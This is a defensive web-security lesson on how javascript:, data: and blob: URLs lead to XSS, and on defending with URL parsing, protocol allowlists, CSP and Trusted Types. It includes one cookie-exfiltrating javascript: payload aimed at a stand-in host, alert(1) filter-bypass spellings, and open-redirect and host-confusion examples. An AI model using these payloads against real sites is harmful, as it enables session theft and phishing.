---
summary: Some URL schemes do more than locate a resource — `javascript:` runs code and `data:` carries a whole document — so a URL taken from user input can become cross-site scripting or phishing. You will learn exactly which contexts execute which schemes, why blocklists fail, and how to defend with parsing, protocol allowlists, CSP, Trusted Types and framework protections.
difficulty: intermediate
minutes: 50
objectives:
  - Explain how javascript:, data: and blob: URLs behave in links, frames, images and navigation
  - Identify URL-accepting DOM sinks where untrusted input becomes script execution
  - Implement a parse-and-allowlist sanitiser and explain why blocklists and regexes fail
  - Layer CSP, Trusted Types and framework protections on top of input validation
  - Recognise related URL attacks such as open redirects and host-confusion tricks
---

## Introduction

Most URLs are addresses: they tell the browser where to fetch something. A few schemes are different. A **`javascript:` URL** contains code, and navigating to it runs that code in the current page. A **`data:` URL** contains the resource itself — an image, a stylesheet or an entire HTML document — inline in the URL. Both are legitimate features, and both turn into vulnerabilities as soon as an application puts an attacker's URL somewhere a browser will follow it.

The typical bug looks harmless. A profile page lets users set a website, and the app renders it:

```html
<a href="{{ user.website }}">My site</a>
```

If the "website" is `javascript:fetch('https://evil.example/?c='+document.cookie)`, every visitor who clicks the link runs the attacker's code with the victim site's privileges. HTML escaping does not help: the value contains no `<` or `"`, so escaping leaves it unchanged. This is a form of **cross-site scripting (XSS)**, covered broadly in [[b3-xss]]; this lesson focuses on the URL-specific part and its defences.

## Before you start

- **URL parsing and normalisation** — especially whitespace stripping and scheme case. See [[b3-url-parsing]].
- **The URL API and `URL.parse`** — see [[b3-url-api]] and [[b3-url-canparse]].
- **XSS and origins** — see [[b3-xss]] and [[b3-same-origin]].
- **Content Security Policy** — see [[b3-csp]].

## The intuition

Think of a receptionist who forwards anything written on a visitor slip. Most slips say "take me to room 12". A `javascript:` slip says "do the following, as if you were the receptionist". A `data:` slip says "pretend this envelope's contents is room 12". The receptionist is honest, but if strangers can write the slips, the building is no longer safe. The fix is not to search slips for scary words — attackers will spell them differently — but to accept only slips in the format "room N".

## javascript: URLs

A `javascript:` URL's path is script source. When the browser **navigates** to it, it evaluates the code in the context of the document doing the navigating; if the result is a string, that string replaces the document. Navigation happens in several places:

| Sink | Runs `javascript:`? |
|---|---|
| `<a href>` / `<area href>` on click | yes |
| `location.href = url`, `location.assign(url)`, `location.replace(url)` | yes |
| `window.open(url)` | yes, in the new window (same origin as opener) |
| `<iframe src>` | yes, in the frame |
| `<form action>` on submit, `<button formaction>` | yes |
| `<img src>`, `<script src>`, `<link href>`, `fetch(url)` | no — these fetch, they do not navigate |

The first five are **URL sinks**: places where an attacker-controlled URL leads to execution. The browser decides what counts as `javascript:` *after* parsing, and the parser is generous. All of these are the `javascript:` scheme:

```js title="scheme-tricks.js"
const inputs = [
  'javascript:alert(1)',
  'JaVaScRiPt:alert(1)',
  ' \tjava\nscript:alert(1)',
  '\x01javascript:alert(1)',
];
for (const s of inputs) console.log(JSON.stringify(s), '->', new URL(s).protocol);
```

```output
"javascript:alert(1)" -> javascript:
"JaVaScRiPt:alert(1)" -> javascript:
" \tjava\nscript:alert(1)" -> javascript:
"\u0001javascript:alert(1)" -> javascript:
```

The scheme is case-insensitive, leading spaces and control characters are trimmed, and tabs and newlines anywhere are removed. In HTML attributes there is one more layer: **character references** are decoded before the URL is parsed, so `href="javascript&colon;alert(1)"` and `href="&#106;avascript:alert(1)"` also execute. A check such as `!url.startsWith('javascript:')` or a regex that looks for the word misses all of these. The only reliable test is the one the browser uses: parse, then look at `protocol`.

> [!WARNING] Escaping is not enough
> HTML-escaping a URL attribute prevents breaking *out* of the attribute; it does nothing about a dangerous value *inside* it. URL attributes need URL validation in addition to escaping.

## data: URLs

A `data:` URL has the form `data:[<mediatype>][;base64],<data>`, for example `data:image/png;base64,iVBORw0…` or `data:text/html,<h1>Hi</h1>`. In an `<img src>` this is useful and safe: images cannot run script, and that includes SVG loaded as an image.

The risk is documents. Before 2017, a link to `data:text/html,…` opened a page whose address bar showed only `data:…`, ideal for phishing forms that imitate a bank's login page. Current browsers **block top-level navigation to `data:` URLs** initiated by a page (Chrome 60+, Firefox 59+, and Safari behaves similarly); typing one into the address bar is still allowed, and downloads are not affected.

`data:` documents can still load inside an `<iframe>`, but they get an **opaque origin** — the origin serialises as `"null"` — so script inside cannot read the embedding page's cookies or DOM. That makes `data:` frames much less dangerous than `javascript:` URLs, but do not allow them from untrusted input: they can still render convincing fake content, and a CSP that allows `data:` in `script-src` lets an attacker load script from one.

## blob: URLs

`URL.createObjectURL(blob)` returns a URL like `blob:https://app.example/1d6c…` that points to data in memory. A blob URL **inherits the origin of the document that created it**, so an HTML blob created by your page runs as your origin when opened. That is safe when you created the Blob from trusted data, and a vulnerability when the Blob's content came from a user upload: opening an uploaded `text/html` file as a blob URL is equivalent to hosting the attacker's page on your origin. Force a download (`<a download>`) or serve user files from a separate origin instead.

## Defence 1: parse and allowlist

The core defence is to parse with the platform parser and allow only the schemes the feature needs — almost always `https:` and `http:`, sometimes `mailto:` or `tel:`. An **allowlist** works where a blocklist fails because new dangerous schemes (and new spellings of old ones) keep appearing, while the set of schemes you need stays small.

```js title="safe-url.js"
const ALLOWED = new Set(['https:', 'http:', 'mailto:']);

function safeHref(input, base = 'https://app.example/') {
  const u = URL.parse(String(input).trim(), base);
  if (!u || !ALLOWED.has(u.protocol)) return 'about:blank';
  return u.href;
}

const tests = [
  'https://ok.example/page',
  '/settings',                      // relative: resolved against our base
  'mailto:help@app.example',
  ' JAVA\tSCRIPT:alert(1)',
  'data:text/html,<script>alert(1)</script>',
  'vbscript:msgbox(1)',
  'not a url at all',
];
for (const t of tests) console.log(JSON.stringify(t).padEnd(44), safeHref(t));
```

```output
"https://ok.example/page"                    https://ok.example/page
"/settings"                                  https://app.example/settings
"mailto:help@app.example"                    mailto:help@app.example
" JAVA\tSCRIPT:alert(1)"                     about:blank
"data:text/html,<script>alert(1)</script>"   about:blank
"vbscript:msgbox(1)"                         about:blank
"not a url at all"                           https://app.example/not%20a%20url%20at%20all
```

Three design choices matter. The function returns the **normalised** `href`, not the input, so the browser will interpret exactly the string that was checked. Relative input is resolved against a known base, so it can only become an `http(s)` URL. And failures map to a harmless value instead of throwing. The last test shows that with a base, junk text becomes a (useless but harmless) relative path; without a base, it would be rejected.

Validate on the server when the value is stored, *and* at render time, because data may enter by other routes (imports, old records, other services).

## Defence 2: Content Security Policy

A **Content Security Policy (CSP)** ([[b3-csp]]) limits what the page may execute. Executing a `javascript:` URL counts as running inline script, so a policy whose `script-src` does not contain `'unsafe-inline'` blocks it — including nonce- or hash-based policies, since a `javascript:` URL cannot carry a nonce. That turns a missed validation into a blocked script and a CSP violation report instead of a compromise. Keep `data:` out of `script-src`, and use `frame-src` to limit what can be framed.

## Defence 3: Trusted Types and frameworks

**Trusted Types** (Chromium 83+; Firefox and Safari have added support more recently) make script-related DOM sinks such as `innerHTML` and `script.src` reject plain strings when the CSP directive `require-trusted-types-for 'script'` is set. Navigations to `javascript:` URLs are also checked under that directive: they are blocked unless a default policy approves the code. Trusted Types do not validate ordinary `a.href` values, so a `javascript:` link set through `href` still relies on validation and the CSP inline-script rule.

Frameworks help too. React escapes text but cannot know which URLs you intend; React 16.9 began logging a warning for `javascript:` URLs in props such as `href`, and React 19 blocks them by replacing the value with a URL that throws instead of running. Angular sanitises URL bindings by default and prefixes unsafe values with `unsafe:`. Vue does not sanitise `:href` bindings, and its documentation tells you to sanitise them yourself. None of these cover `location.href = …` or `window.open(…)` in your own code.

## Related URL attacks

- **Open redirect.** `/login?next=https://evil.example` sends users to an attacker after a trusted page. Validate `next` with the same parse-then-check approach, requiring your own origin. See [[b3-open-redirect]]. Watch for `//evil.example` and `/\evil.example`, which are relative references that switch host: `new URL('/\\evil.example', 'https://good.example').href` is `https://evil.example/`.
- **Host confusion.** `https://good.example@evil.example/` and `https://evil.example\@good.example` both have host `evil.example`. Compare `u.hostname` or `u.origin`, never substrings.
- **Look-alike hosts.** Internationalised names can imitate others; browsers show Punycode in the address bar for suspicious mixes, but your allowlists should compare exact hostnames.
- **`target="_blank"` and `window.opener`.** A link opened in a new tab could historically navigate its opener; modern browsers imply `rel="noopener"`. See [[b3-window-opener]].

## Worked example: rendering user links safely

```js title="render-links.js"
const ALLOWED = new Set(['https:', 'http:']);
const OWN_ORIGIN = 'https://app.example';

function linkAttrs(input) {
  const u = URL.parse(String(input).trim());
  if (!u || !ALLOWED.has(u.protocol) || u.username || u.password) return null;
  const external = u.origin !== OWN_ORIGIN;
  return {
    href: u.href,
    rel: external ? 'noopener noreferrer nofollow ugc' : undefined,
    target: external ? '_blank' : undefined,
  };
}

console.log(linkAttrs('https://blog.example/post'));
console.log(linkAttrs('https://app.example/help'));
console.log(linkAttrs('javascript:alert(document.domain)'));
console.log(linkAttrs('https://app.example@evil.example/'));
```

```output
{
  href: 'https://blog.example/post',
  rel: 'noopener noreferrer nofollow ugc',
  target: '_blank'
}
{ href: 'https://app.example/help', rel: undefined, target: undefined }
null
null
```

User-generated links get `ugc` and `nofollow` for search engines and `noopener noreferrer` for isolation. A `null` result means "render plain text instead of a link". The fourth case is rejected because it carries userinfo — its host is `evil.example`, even though it starts with the app's name.

## Common mistakes

- **Blocklisting `javascript:` with `startsWith` or a regex.** Case, whitespace, control characters and HTML entities defeat it.
- **Validating the input but outputting something else.** Output the parsed `href`.
- **Trusting HTML escaping for URL attributes.** It stops attribute breakout, not dangerous schemes.
- **Assuming the framework handles it.** Coverage differs between frameworks and never covers `location` or `window.open` calls in your code.
- **Opening uploaded files as blob URLs.** Their HTML runs on your origin.
- **Checking `url.includes('good.example')` for redirects.** Compare parsed origins.

## Interview perspective

**"A user sets their profile website. How do you render it safely?"** Parse with `URL`, allowlist `http:`/`https:`, render the normalised `href`, add `rel` attributes, and back it with a CSP without `'unsafe-inline'`. Explain why escaping alone fails.

**"Why are `data:` URLs less dangerous than `javascript:` URLs today?"** Top-level `data:` navigation is blocked and framed `data:` documents get an opaque origin, while `javascript:` runs in the current origin.

**"Why an allowlist?"** Parsers accept many spellings; you cannot enumerate bad inputs, but you can enumerate the few good schemes.

```quiz
Q: Which check correctly rejects `' JaVa\tScript:alert(1)'` as a link target?
- [ ] `!input.startsWith('javascript:')`
- [ ] `!/javascript:/i.test(input)`
- [x] `['http:', 'https:'].includes(new URL(input).protocol)`
- [ ] HTML-escaping the value before inserting it
> The parser trims the leading space, removes the tab and lower-cases the scheme, producing `javascript:`. `startsWith` and the regex see the tab and fail to match; escaping leaves the value unchanged. Allowlisting the parsed protocol rejects it.
```

```quiz
Q: What happens in current Chrome when a page runs `location.href = 'data:text/html,<h1>Login</h1>'`?
- [ ] The HTML renders in the tab with the page's origin
- [x] The navigation is blocked
- [ ] The HTML renders with an opaque origin in the tab
- [ ] The browser downloads the HTML as a file
> Since Chrome 60 (and Firefox 59), page-initiated top-level navigations to `data:` URLs are blocked to stop phishing. The same URL in an iframe would load with an opaque origin.
```

```quiz
Q: Your CSP is `script-src 'nonce-abc123'`. A link with `href="javascript:alert(1)"` is clicked. What happens?
- [ ] The script runs because the page has a nonce
- [x] It is blocked, because `javascript:` URLs count as inline script and cannot carry a nonce
- [ ] It runs, because CSP only applies to `<script>` elements
- [ ] It is blocked only if `data:` is missing from `script-src`
> Executing a `javascript:` URL is inline script execution. Without `'unsafe-inline'`, and with no way to attach a nonce, CSP blocks it and reports a violation.
```

## Practice

1. Write `safeRedirect(next)` that accepts only paths on your own origin, rejecting `//evil.example`, `/\evil.example` and absolute URLs to other origins.
2. List every place in a codebase you know where a string flows into `href`, `src`, `location` or `window.open`, and classify each as trusted or untrusted.
3. Write a CSP that would contain a missed `javascript:` link, and explain what it breaks if the app uses inline `onclick` handlers.

## Quick revision {#quick-revision}

- `javascript:` executes on navigation sinks: `a/area href`, `location.*`, `window.open`, `iframe src`, `form action`, `formaction`. Not on fetch-type sinks (`img`, `script src`, `fetch`).
- Parser leniency: case-insensitive, trims leading spaces/control chars, deletes tabs/newlines; HTML entities decoded before parsing.
- `data:` top-level navigation from pages is blocked (Chrome 60+, Firefox 59+); framed `data:` documents have opaque origin; images are safe.
- `blob:` URLs inherit the creator's origin; never open user-uploaded HTML as a blob.
- Defend by parse → allowlist `protocol` → output normalised `href`; validate on store and render.
- CSP without `'unsafe-inline'` blocks `javascript:` URLs; Trusted Types guard script-related sinks.
- React 19 blocks `javascript:` in props; Angular sanitises; Vue does not.
- Related: open redirects, `//host` and `/\host`, userinfo host confusion; compare parsed origins.

## Key takeaways {#key-takeaways}

- Some URLs are code or documents, so any URL from users is untrusted input that needs validation.
- Use the browser's parser and an allowlist; string checks lose to the parser's leniency.
- Output the URL you validated, not the one you received.
- Layer defences: validation, CSP, Trusted Types and framework protections each catch what the others miss.
- The same parse-then-compare habit prevents open redirects and host-confusion bugs.
